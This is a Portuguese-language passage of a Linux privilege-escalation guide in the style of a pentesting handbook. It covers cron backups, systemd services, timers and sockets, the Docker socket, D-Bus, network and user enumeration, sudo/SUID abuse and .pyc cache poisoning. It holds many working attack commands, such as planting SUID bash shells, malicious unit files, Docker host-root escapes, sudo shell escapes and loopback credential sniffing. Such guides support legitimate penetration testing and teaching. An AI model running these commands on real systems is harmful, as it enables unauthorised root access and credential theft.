### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>Backups executados como root que preservam os bits de modo definidos pelo invasor (pg_basebackup)

Se um cron de propriedade do root executar `pg_basebackup` (ou qualquer cópia recursiva) sobre um diretório de banco de dados no qual você pode gravar, você pode colocar um **binário SUID/SGID** que será copiado novamente como **root:root** , com os mesmos bits de modo, para o destino do backup.<sup>[[26]](#references)</sup>

Fluxo típico de descoberta (como usuário de banco de dados com poucos privilégios):
- Use `pspy` para identificar um cron do root que chama algo como `/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/` a cada minuto.
- Confirme que você pode gravar no cluster de origem (por exemplo, `/var/lib/postgresql/14/main`) e que o destino (`/opt/backups/current`) passa a pertencer ao root após a execução da tarefa.

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

Isso funciona porque `pg_basebackup` preserva os bits de modo dos arquivos ao copiar o cluster; quando executado pelo root, os arquivos de destino herdam **a propriedade do root + os bits SUID/SGID escolhidos pelo invasor**. Qualquer rotina semelhante de backup/cópia privilegiada que mantenha as permissões e grave em um local executável é vulnerável.

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>Tarefas cron invisíveis

É possível criar uma tarefa cron **colocando um retorno de carro após um comentário** (sem caractere de nova linha), e a tarefa cron funcionará. Exemplo (observe o caractere de retorno de carro):

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

Para detectar esse tipo de entrada furtiva, inspecione os arquivos cron com ferramentas que exibam caracteres de controle:

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>Serviços

### <span class="translation-source-anchor" id="writable-service-files"></span>Arquivos _.service_ graváveis

Verifique se você pode gravar em algum arquivo `.service`; se puder, **poderá modificá-lo** para que **execute** seu **backdoor quando o serviço for** **iniciado**, **reiniciado** ou **parado** (talvez você precise esperar até que a máquina seja reiniciada).\
Por exemplo, crie seu backdoor dentro do arquivo .service com **`ExecStart=/tmp/script.sh`**

### <span class="translation-source-anchor" id="writable-service-binaries"></span>Binários de serviço graváveis

Tenha em mente que, se você tiver **permissão de gravação nos binários executados pelos serviços**, poderá substituí-los por backdoors para que, quando os serviços forem executados novamente, os backdoors também sejam executados.

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>PATH do systemd - caminhos relativos

Você pode ver o PATH usado pelo **systemd** com:

```bash
systemctl show-environment
```

Se descobrir que pode **gravar** em alguma das pastas do caminho, talvez consiga **escalar privilégios**. Procure **caminhos relativos usados nos arquivos de configuração dos serviços** , como:

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

Em seguida, crie um **executável** com o **mesmo nome do binário do caminho relativo** dentro de uma pasta do PATH do systemd na qual você possa gravar e, quando for solicitado ao serviço que execute a ação vulnerável (**Iniciar**, **Parar**, **Recarregar**), seu **backdoor será executado** (usuários sem privilégios geralmente não podem iniciar/parar serviços, mas verifique se você pode usar `sudo -l`).

**Saiba mais sobre serviços com `man systemd.service`.**

## <span class="translation-source-anchor" id="timers"></span>**Temporizadores**

**Temporizadores** são arquivos de unidade do systemd cujo nome termina em `**.timer**` e que controlam arquivos `**.service**` ou eventos. **Temporizadores** podem ser usados como alternativa ao cron, pois têm suporte integrado a eventos de horário de calendário e a eventos de tempo monotônico, além de poderem ser executados de forma assíncrona.

Você pode enumerar todos os temporizadores com:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>Temporizadores com permissão de escrita

Se você puder modificar um temporizador, poderá fazê-lo executar algumas unidades de systemd.unit (como um `.service` ou um `.target`)

```bash
Unit=backdoor.service
```

Na documentação, você pode ler o que é a Unit:

> A unidade a ser ativada quando este temporizador expirar. O argumento é o nome de uma unidade cujo sufixo não é ".timer". Se não for especificado, este valor assume como padrão um serviço com o mesmo nome da unidade do temporizador, exceto pelo sufixo. (Veja acima.) Recomenda-se que o nome da unidade ativada e o nome da unidade do temporizador sejam idênticos, exceto pelo sufixo.

Portanto, para abusar desta permissão, você precisaria:

- Encontrar alguma unidade do systemd (como um `.service`) que esteja **executando um binário com permissão de escrita**
- Encontrar alguma unidade do systemd que esteja **executando um caminho relativo** e sobre a qual você tenha **permissões de escrita** no **PATH do systemd** (para se passar por esse executável)

**Saiba mais sobre temporizadores com `man systemd.timer`.**

### <span class="translation-source-anchor" id="enabling-timer"></span>**Ativando um temporizador**

Para ativar um temporizador, você precisa de privilégios de root e executar:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

Observe que o **temporizador** é **ativado** criando um link simbólico para ele em `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer`

## <span class="translation-source-anchor" id="sockets"></span>Soquetes

Os sockets de domínio Unix (UDS) permitem a **comunicação entre processos** na mesma máquina ou em máquinas diferentes, dentro de modelos cliente-servidor. Eles utilizam arquivos descritores padrão do Unix para a comunicação entre computadores e são configurados por meio de arquivos `.socket`.<sup>[[14]](#references)</sup>

Os sockets podem ser configurados usando arquivos `.socket`.

**Saiba mais sobre sockets com `man systemd.socket`.** Nesse arquivo, vários parâmetros interessantes podem ser configurados:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: Essas opções são diferentes, mas, em resumo, servem para **indicar onde o socket vai escutar** (o caminho do arquivo de socket AF_UNIX, o endereço IPv4/6 e/ou o número da porta em que escutar etc.)
- `Accept`: Recebe um argumento booleano. Se **verdadeiro**, uma **instância do serviço é iniciada para cada conexão recebida** e somente o socket da conexão é passado a ela. Se **falso**, todos os sockets de escuta são **passados à unidade de serviço iniciada**, e apenas uma unidade de serviço é iniciada para todas as conexões. Este valor é ignorado para sockets de datagrama e FIFOs, nos quais uma única unidade de serviço trata incondicionalmente todo o tráfego recebido. **O padrão é false**. Por motivos de desempenho, recomenda-se escrever novos daemons somente de uma forma compatível com `Accept=no`.
- `ExecStartPre`, `ExecStartPost`: Recebem uma ou mais linhas de comando, que são **executadas antes** ou **depois** de os **sockets**/FIFOs de escuta serem **criados** e associados, respectivamente. O primeiro token da linha de comando deve ser um nome de arquivo absoluto, seguido dos argumentos do processo.
- `ExecStopPre`, `ExecStopPost`: **Comandos** adicionais que são **executados antes** ou **depois** de os **sockets**/FIFOs de escuta serem **fechados** e removidos, respetivamente.
- `Service`: Especifica o nome da unidade de **serviço** **a ativar** com **tráfego de entrada**. Esta definição só é permitida para sockets com Accept=no. Por predefinição, corresponde ao serviço com o mesmo nome do socket (com o sufixo substituído). Na maioria dos casos, não deverá ser necessário usar esta opção.

### <span class="translation-source-anchor" id="writable-socket-files"></span>Ficheiros .socket com permissões de escrita

Se encontrar um ficheiro `.socket` com permissões de **escrita** , pode **adicionar** algo como `ExecStartPre=/home/kali/sys/backdoor` no início da secção `[Socket]`, e a backdoor será executada antes de o socket ser criado. Por isso, **provavelmente terá de esperar até a máquina ser reiniciada.**\
_Note que o sistema tem de estar a usar essa configuração de ficheiro de socket, caso contrário a backdoor não será executada_

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>Ativação de sockets + caminho de unidade com permissões de escrita (criar o serviço em falta)

Outra configuração incorreta de grande impacto é:

- uma unidade de socket com `Accept=no` e `Service=<name>.service`
- a unidade de serviço referenciada está em falta
- um atacante pode escrever em `/etc/systemd/system` (ou noutro caminho de pesquisa de unidades)

Nesse caso, o atacante pode criar `<name>.service`, e depois gerar tráfego para o socket para que o systemd carregue e execute o novo serviço como root.

Fluxo rápido:

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>Sockets com permissões de escrita

Se **identificar algum socket com permissões de escrita** (_estamos a falar de sockets Unix, não dos ficheiros de configuração `.socket`_), então **pode comunicar** com esse socket e talvez explorar uma vulnerabilidade.

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Enumerar sockets Unix

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>Ligação direta

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**Exemplo de exploração:**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>Sockets HTTP

Note que pode haver alguns **sockets à escuta de pedidos HTTP** (_não estou a falar de ficheiros .socket, mas de ficheiros que funcionam como sockets Unix_). Pode verificar isto com:

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

Se o socket **responder a um pedido HTTP** , então pode **comunicar** com ele e talvez **explorar alguma vulnerabilidade**.

### <span class="translation-source-anchor" id="writable-docker-socket"></span>Socket Docker com permissões de escrita

O socket do Docker, geralmente encontrado em `/var/run/docker.sock`, é um ficheiro crítico que deve ser protegido. Por padrão, é gravável pelo usuário `root` e pelos membros do grupo `docker`. Ter acesso de gravação a este socket pode levar à escalação de privilégios. Veja a seguir uma explicação de como isso pode ser feito e métodos alternativos caso a CLI do Docker não esteja disponível.

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Escalação de privilégios com a CLI do Docker**

Se você tiver acesso de gravação ao socket do Docker, poderá escalar privilégios usando os seguintes comandos:<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

Esses comandos permitem executar um contêiner com acesso no nível de root ao sistema de arquivos do host.

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**Usando a API do Docker diretamente**

Nos casos em que a CLI do Docker não está disponível, ainda é possível abusar do socket do Docker usando HTTP bruto sobre o socket Unix. O fluxo mais confiável é:

- criar um contêiner auxiliar de longa duração com a raiz do host montada por bind
- iniciá-lo
- criar uma instância `exec` dentro desse contêiner auxiliar
- iniciar a instância `exec` e ler a saída pela API

**Listar imagens do Docker**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**Criar e iniciar um contêiner auxiliar**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**Criar uma instância exec**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**Iniciar a instância exec e ler a saída**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

Esse padrão costuma ser mais robusto do que tentar controlar `attach` manualmente com `socat` ou `nc -U`. Depois que você conseguir criar um contêiner auxiliar com `/:/host`, poderá usar outras instâncias de `exec` para ler arquivos como `/host/root/...`, adicionar chaves SSH em `/host/root/.ssh` ou modificar arquivos de inicialização do host.

### <span class="translation-source-anchor" id="others"></span>Outros

Observe que, se você tiver permissões de gravação no socket do Docker por estar **no grupo `docker`** , terá [**mais maneiras de escalar privilégios**](../../user-information/interesting-groups-linux-pe/index.html#docker-group). Se a [**API do Docker estiver escutando em uma porta** , também será possível comprometê-la](../../../network-services-pentesting/2375-pentesting-docker.md#compromising).

Confira **outras maneiras de escapar de contêineres ou abusar dos ambientes de execução de contêineres para escalar privilégios** em:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Escalação de privilégios com Containerd (ctr)

Se você descobrir que pode usar o comando **`ctr`** , leia a página a seguir, pois **talvez seja possível abusar dele para escalar privilégios**:


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>Escalação de privilégios com **RunC**

Se descobrir que pode usar o comando **`runc`** , leia a página a seguir, pois **talvez seja possível abusar dele para elevar privilégios**:


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

O D-Bus é um sofisticado **sistema de comunicação entre processos (IPC)** que permite que os aplicativos interajam e compartilhem dados com eficiência. Projetado para os sistemas Linux modernos, ele oferece uma estrutura robusta para diferentes formas de comunicação entre aplicativos.<sup>[[16]](#references)</sup>

O sistema é versátil e oferece suporte à IPC básica, que aprimora a troca de dados entre processos, semelhante a **sockets de domínio UNIX aprimorados**. Além disso, ele ajuda a transmitir eventos ou sinais, promovendo a integração perfeita entre os componentes do sistema. Por exemplo, um sinal de um daemon Bluetooth sobre uma chamada recebida pode fazer com que um reprodutor de música silencie o áudio, melhorando a experiência do usuário. Além disso, o D-Bus oferece suporte a um sistema de objetos remotos, simplificando solicitações de serviços e invocações de métodos entre aplicativos e otimizando processos que tradicionalmente eram complexos.

O D-Bus opera com um **modelo de permitir/negar**, gerenciando as permissões de mensagens (chamadas de métodos, emissões de sinais etc.) com base no efeito cumulativo das regras de política correspondentes. Essas políticas especificam as interações com o barramento e podem permitir a elevação de privilégios por meio da exploração dessas permissões.

Veja um exemplo de política em `/etc/dbus-1/system.d/wpa_supplicant.conf`, que detalha as permissões para o usuário root possuir, enviar mensagens para e receber mensagens de `fi.w1.wpa_supplicant1`.

As políticas sem usuário ou grupo especificado se aplicam universalmente, enquanto as políticas de contexto "default" se aplicam a tudo que não estiver abrangido por outras políticas específicas.

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**Aprenda aqui a enumerar e explorar uma comunicação D-Bus:**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**Rede**

É sempre interessante enumerar a rede e descobrir a posição da máquina.

### <span class="translation-source-anchor" id="generic-enumeration"></span>Enumeração genérica

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

Se uma entrada ativa em `/etc/inetd.conf` executar o `telnetd` do GNU Inetutils como root, verifique a versão do binário configurado e o serviço que está escutando localmente, mesmo que a porta esteja vinculada apenas à interface de loopback. O GNU Inetutils das versões 1.9.3 a 2.7 tinha uma [falha que permitia ignorar a autenticação do Telnet](https://seclists.org/oss-sec/2026/q1/89), na qual o `USER` fornecido pelo cliente chegava ao `login -f` (CVE-2026-24061). Uma string de processo ou versão é um indício; confirme o status dos patches do fornecedor e qual daemon está realmente em execução antes de considerar que há exposição. O [guia do Telnet](../../../network-services-pentesting/pentesting-telnet.md) contém mais detalhes.

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>Triagem rápida da filtragem de saída

Se o host consegue executar comandos, mas os callbacks falham, diferencie rapidamente a filtragem de DNS, transporte, proxy e rotas:

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>Portas abertas

Verifique sempre os serviços de rede em execução na máquina com os quais você não conseguiu interagir antes de acessá-la:

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

Classifique os serviços que estão escutando pelo endereço de vinculação:

- `0.0.0.0` / `[::]`: exposto em todas as interfaces locais.
- `127.0.0.1` / `::1`: somente local (bons candidatos para túnel/encaminhamento).
- IPs internos específicos (por exemplo, `10.x`, `172.16/12`, `192.168.x`, `fe80::`): geralmente acessíveis apenas a partir de segmentos internos.

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>Fluxo de trabalho para triagem de serviços somente locais

Quando você compromete um host, os serviços vinculados a `127.0.0.1` muitas vezes se tornam acessíveis pela primeira vez a partir do seu shell. Um fluxo de trabalho local rápido é:

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>LinPEAS como scanner de rede (modo somente rede)

Além das verificações locais de PE, o linPEAS pode ser executado como um scanner de rede direcionado. Ele usa os binários disponíveis em `$PATH` (normalmente `fping`, `ping`, `nc`, `ncat`) e não instala ferramentas.

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

Se você passar `-d`, `-p` ou `-i` sem `-t`, o linPEAS se comporta como um scanner de rede puro (ignorando o restante das verificações de escalonamento de privilégios).

### <span class="translation-source-anchor" id="sniffing"></span>Interceção

Verifique se você consegue farejar o tráfego. Se conseguir, talvez possa capturar algumas credenciais.

```
timeout 1 tcpdump
```

Verificações práticas rápidas:

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

O loopback (`lo`) é especialmente valioso após a exploração, pois muitos serviços somente internos expõem tokens/cookies/credenciais nele:

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

Capture agora, analise depois:

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>Usuários

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>Enumeração genérica

Verifique **quem** você é, quais **privilégios** tem, quais **usuários** estão nos sistemas, quais podem **fazer login** e quais têm **privilégios de root:**

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>UID alto

Algumas versões do Linux foram afetadas por um bug que permite que usuários com **UID > INT_MAX** escalem privilégios. Mais informações: [aqui](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [aqui](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) e [aqui](https://twitter.com/paragonsec/status/1071152249529884674).<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
**Explore-o** usando: **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>Grupos

Verifique se você é **membro de algum grupo** que possa conceder privilégios de root:


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>Área de transferência

Verifique se há algo interessante na área de transferência (se possível)

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>Política de senhas

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>Senhas conhecidas

Se você **souber alguma senha** do ambiente, **tente fazer login como cada usuário** usando-a.

### <span class="translation-source-anchor" id="su-brute"></span>Força bruta com su

Se você não se importar em gerar muito ruído e os binários `su` e `timeout` estiverem presentes no computador, pode tentar forçar a senha de um usuário usando [su-bruteforce](https://github.com/carlospolop/su-bruteforce).\
O [**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) também tenta forçar senhas de usuários com o parâmetro `-a`.

## <span class="translation-source-anchor" id="writable-path-abuses"></span>Abusos de PATH gravável

### <span class="translation-source-anchor" id="path-1"></span>$PATH

Se você descobrir que pode **escrever em alguma pasta do $PATH** , talvez consiga escalar privilégios **criando uma porta dos fundos na pasta gravável** com o nome de algum comando que será executado por outro usuário (idealmente, root) e que **não seja carregado de uma pasta localizada antes** da sua pasta gravável no $PATH.

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO e SUID

Talvez você tenha permissão para executar algum comando usando sudo ou ele pode ter o bit suid ativado. Verifique usando:

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

Alguns **comandos inesperados permitem ler e/ou gravar arquivos, ou até executar um comando**.<sup>[[8]](#references)</sup> Por exemplo:

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

A configuração do sudo pode permitir que um usuário execute algum comando com os privilégios de outro usuário sem saber a senha.

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

Neste exemplo, o usuário `demo` pode executar `vim` como `root`; agora é fácil obter um shell adicionando uma chave SSH ao diretório do root ou chamando `sh`.

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>Comparação Bash sem aspas em um script sudo

No Bash, o lado direito de `[[ "$protected" == $candidate ]]` é um padrão. Se um script sudo com privilégios de root preencher `candidate` a partir de um arquivo controlado pelo chamador, um valor como `prefix*` pode corresponder ao início de uma string protegida. Caminhos diferentes de sucesso e erro podem então revelar um oráculo de prefixos. Coloque o lado direito entre aspas (`[[ "$protected" == "$candidate" ]]`) quando a intenção for uma comparação literal. Antes de considerar explorável uma comparação sem aspas, verifique os argumentos reais do sudo, a origem das entradas e o comportamento observável dos ramos. O [manual do GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html) define esse comportamento de padrões.

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>Arquivos de projeto do PrusaSlicer com sudo

Uma concessão irrestrita de sudo com capacidade de root para `prusaslicer` ou `prusa-slicer` merece ser analisada se quem a invoca puder escolher o projeto `.3mf` a ser fatiado. Um projeto pode conter um script de pós-processamento executado quando o G-code é exportado; projetos maliciosos podem executar comandos no PrusaSlicer até a versão 2.6.1 ([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)). Confirme a regra efetiva do sudo, a versão do binário e os patches do fornecedor, a origem do projeto e se o caminho de exportação relevante é executado antes de concluir que o limite de privilégios pode ser alcançado. Um argumento de projeto fixo ou uma política `NOEXEC` efetiva pode alterar o resultado. Encontrar o fatiador instalado, por si só, não comprova um caminho de escalonamento de privilégios.

### SETENV

Esta diretiva permite que o usuário **defina uma variável de ambiente** ao executar algo:

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

Este exemplo, **baseado na máquina Admirer do HTB**, era **vulnerável** ao **sequestro de PYTHONPATH** para carregar uma biblioteca Python arbitrária durante a execução do script como root:

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>Envenenamento de `__pycache__` / `.pyc` gravável em importações Python permitidas pelo sudo

Se um **script Python permitido pelo sudo** importar um módulo cujo diretório do pacote contenha um **`__pycache__` gravável**, talvez seja possível substituir o `.pyc` em cache e executar código como o usuário privilegiado na próxima importação.<sup>[[30]](#references)</sup>

- Por que funciona:
  - O CPython armazena os caches de bytecode em `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup>
  - O interpretador valida o **cabeçalho** (metadados de magic + timestamp/hash vinculados ao código-fonte) e, em seguida, executa o objeto de código serializado armazenado após esse cabeçalho.
  - Se você puder **excluir e recriar** o arquivo em cache porque o diretório é gravável, ainda será possível substituir um `.pyc` pertencente ao root, mas não gravável.
- Caminho típico:
  - `sudo -l` mostra um script ou wrapper Python que você pode executar como root.
  - Esse script importa um módulo local de `/opt/app/`, `/usr/local/lib/...` etc.
  - O diretório `__pycache__` do módulo importado pode ser gravado pelo seu usuário ou por qualquer pessoa.

Enumeração rápida:

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

Se puder inspecionar o script privilegiado, identifique os módulos importados e o caminho do cache:<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

Fluxo de exploração:

1. Execute uma vez o script permitido pelo sudo para que o Python crie o arquivo de cache legítimo, caso ele ainda não exista.
2. Leia os primeiros 16 bytes do `.pyc` legítimo e reutilize-os no arquivo envenenado.
3. Compile um objeto de código com a carga útil, aplique `marshal.dumps(...)`, exclua o arquivo de cache original e recrie-o com o cabeçalho original seguido do seu bytecode malicioso.
4. Execute novamente o script permitido pelo sudo para que a importação execute seu payload como root.

Observações importantes:

- Reutilizar o cabeçalho original é fundamental, pois o Python verifica os metadados do cache em relação ao arquivo-fonte, não se o corpo do bytecode realmente corresponde à fonte.
- Isso é especialmente útil quando o arquivo-fonte pertence ao root e não pode ser gravado, mas o diretório `__pycache__` que o contém pode.
